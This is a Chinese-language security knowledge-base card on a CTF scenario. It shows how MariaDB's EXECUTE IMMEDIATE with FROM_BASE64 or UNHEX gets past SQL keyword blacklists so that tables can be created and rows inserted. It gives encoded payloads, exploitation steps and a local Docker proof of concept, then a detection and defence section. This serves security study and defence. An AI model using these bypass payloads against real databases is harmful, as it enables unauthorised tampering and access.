---
id: web-generic-sqli-mariadb-execute-immediate-base64-blacklist-bypass
title: MariaDB EXECUTE IMMEDIATE + FROM_BASE64 动态 SQL：绕过 select/create/insert 等关键字黑名单建表
type: scenario
domain: web
path: web/generic/sqli
technique: mariadb-execute-immediate-encoded-dynamic-sql-blacklist-bypass
aliases:
- EXECUTE IMMEDIATE 绕过黑名单
- FROM_BASE64 动态 SQL
- MariaDB 关键字过滤绕过
- SQL 控制台黑名单建表
- 动态 SQL 绕过 WAF 关键字
- 不存在表自建
tags:
- sqli
- mariadb
- mysql
- blacklist-bypass
- dynamic-sql
- execute-immediate
- base64
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: '>= 10.0.3（原文：MariaDB 10.0.3 之后新增 EXECUTE IMMEDIATE）'
verification:
  verified_by: verifier-V742
  verified_at: '2026-11-14T08:21:28+08:00'
  notes: 已对照原文与图07-10核对：图07 MariaDB 10.11.2 容器启动（截图实际端口映射 4406:7706，正文文字写 3306，已按截图修正并注释）；图08/09 select * from time_zone 与 EXECUTE IMMEDIATE 'select * from time_zone' 均返回 1790 行；图10 两条 FROM_BASE64 分别建表/插入成功并 select 出 admin/123456。已把卡内 INSERT 的 base64 恢复为原文原串 SU5TRVJUIElOVE8g...ICgnYWRtaW4nLCAnMTIzNDU2Jyk=（原卡为重新生成的等价串）；CREATE 串与原文一致。按原文『MariaDB 10.0.3 之后新增 EXECUTE IMMEDIATE』set-versions 为 >= 10.0.3。黑名单列表与 admin.php PDO 逻辑与原文一致；主从复制预期解仍以未验证变体保留。未验证点：未在真实挑战环境复跑；frontmatter 无 sources/source_url（来源 xz.aliyun.com/news/11836）。
---

## 一句话结论

当题目/目标提供一个 SQL 执行入口并用关键字黑名单（`select`、`create`、`insert`、`set`、`load`、`update`、`rename`、`PREPARE` 等）拦截时，MariaDB 10.0.3+ 的 `EXECUTE IMMEDIATE <字符串表达式>` 可在单条语句里动态构造并执行任意 SQL；把被禁语句用 `FROM_BASE64()`/`UNHEX()` 编码后传入，原始输入不含黑名单词，即可在目标库建表、插数据，满足另一个只查特定表的后台页面从而拿到 flag。

## 原理

- `EXECUTE IMMEDIATE stmt_string [INTO var_name [, ...]]` 是 MariaDB 10.0.3 引入的复合语句动态 SQL，`stmt_string` 可以是任意字符串表达式（包括函数调用），服务端先求值再执行。因此 `EXECUTE IMMEDIATE FROM_BASE64('...')` 实际执行的是解码后的 SQL。
- 黑名单只匹配“原始提交的文本”，看不到动态 SQL 解码后的内容；`CREATE/INSERT/SELECT` 等词可以不出现在输入里。`UNHEX()`、`CHAR()`、十六进制字面量同理。
- 文章场景：`admin.php` 用 PDO 预编译 `select * from ctf.admin where username=? and password=?`，本身不可注入，但目标库中 `ctf.admin` 表不存在。另一个可执行 SQL 的表单是攻击面：用动态 SQL 自建 `admin` 表并插入已知账号，`admin.php` 查询命中后 `readfile('/flag')`。
- 成立前提是当前数据库账号具备建表/插入权限，且过滤函数（`EXECUTE`、`FROM_BASE64`、`UNHEX`）不在黑名单里——文章环境的黑名单恰好不包含它们。

## 触发条件

- 存在可向目标数据库提交 SQL 的入口（SQL 控制台、低权限查询页面、注入点等）。
- 数据库为 MariaDB 10.0.3+（引入了 `EXECUTE IMMEDIATE`）；MySQL 无此语法，需要 `PREPARE`（常被过滤）。
- 黑名单未覆盖 `EXECUTE`、`FROM_BASE64`、`UNHEX`、`CHAR` 等动态执行/编码函数。
- 当前账号有 `CREATE`/`INSERT` 权限；目标业务查询依赖某张缺失或可被覆盖的表。

## 利用步骤

1. 确认版本与语法：`EXECUTE IMMEDIATE 'select * from time_zone';` 能返回结果即说明动态 SQL 可用（文章在 MariaDB 10.11 容器中验证）。
2. 把要执行的语句 base64 编码：`CREATE TABLE admin (username VARCHAR(20), password VARCHAR(20))`。
3. 执行建表：

```sql
EXECUTE IMMEDIATE FROM_BASE64('Q1JFQVRFIFRBQkxFIGFkbWluICh1c2VybmFtZSBWQVJDSEFSKDIwKSwgcGFzc3dvcmQgVkFSQ0hBUigyMCkp');
```

4. 执行插入（同样 base64）：

```sql
EXECUTE IMMEDIATE FROM_BASE64('SU5TRVJUIElOVE8gYWRtaW4gKHVzZXJuYW1lLCBwYXNzd29yZCkgVkFMVUVTICgnYWRtaW4nLCAnMTIzNDU2Jyk=');
```

5. 用 `select * from admin;` 验证（若 `select` 也被禁，用 `EXECUTE IMMEDIATE FROM_BASE64(...)` 包一层查询）。
6. 访问依赖该表的后台页面（文章 `admin.php`），提交插入的账号口令，命中查询即返回 flag。

## PoC

文章在本地 MariaDB 容器中的验证过程：

```bash
docker run -p 127.0.0.1:4406:7706 --name mdb -e MARIADB_ROOT_PASSWORD=Password123! -d mariadb:latest
# 正文文字写的是 3306:7706，图 07 截图中的实际命令为 4406:7706
docker exec -it mdb mariadb --user root -pPassword123!
```

```sql
select * from time_zone;                                  -- 1790 rows in set
EXECUTE IMMEDIATE 'select * from time_zone';              -- 同样返回 1790 行
EXECUTE IMMEDIATE FROM_BASE64('Q1JFQVRFIFRBQkxFIGFkbWluICh1c2VybmFtZSBWQVJDSEFSKDIwKSwgcGFzc3dvcmQgVkFSQ0hBUigyMCkp');  -- Query OK, 0 rows affected
EXECUTE IMMEDIATE FROM_BASE64('SU5TRVJUIElOVE8gYWRtaW4gKHVzZXJuYW1lLCBwYXNzd29yZCkgVkFMVUVTICgnYWRtaW4nLCAnMTIzNDU2Jyk=');  -- Query OK, 1 row affected
select * from admin;                                      -- admin / 123456
```

## 变体与关联

- 编码替代：`UNHEX('...')`、`CHAR(0x43,0x52,...)`、`0x...` 十六进制字符串、字符串拼接；本质都是让禁词不出现在原始输入。
- 数据库差异：MySQL 需 `PREPARE stmt FROM ...; EXECUTE stmt;`，`PREPARE` 常被黑名单覆盖；MariaDB 的 `EXECUTE IMMEDIATE` 省去两步且在部分过滤下更隐蔽。
- 原文给出的预期解是 MariaDB 主从复制：`CHANGE MASTER TO`/`START SLAVE` 不在黑名单，把目标库配置成攻击者 MySQL 的从库，在主库 `CREATE/INSERT` 后复制到目标库；原文只给出配置思路与命令，未展示挑战环境的端到端验证，使用前需自行确认权限与网络可达性。
- 同类“黑名单关键字绕过”思路见 SQL 注入绕过类卡片（大小写/内联注释/编码/等价函数）。

## 检测与防御

- 业务不应提供任意 SQL 执行入口；只读查询使用白名单与参数化，禁用多语句与动态 SQL。
- 数据库账号最小权限：Web/业务账号不给 `CREATE`/`INSERT`/`DROP`；敏感表结构变更走审批与审计。
- 监控 `EXECUTE IMMEDIATE`、`FROM_BASE64`/`UNHEX` 在 SQL 文本中的出现，以及运行期建表/插入事件（general log、审计插件）。
- WAF 规则同时匹配函数名与编码后的内容很难，建议以数据库侧权限与审计为主要控制。
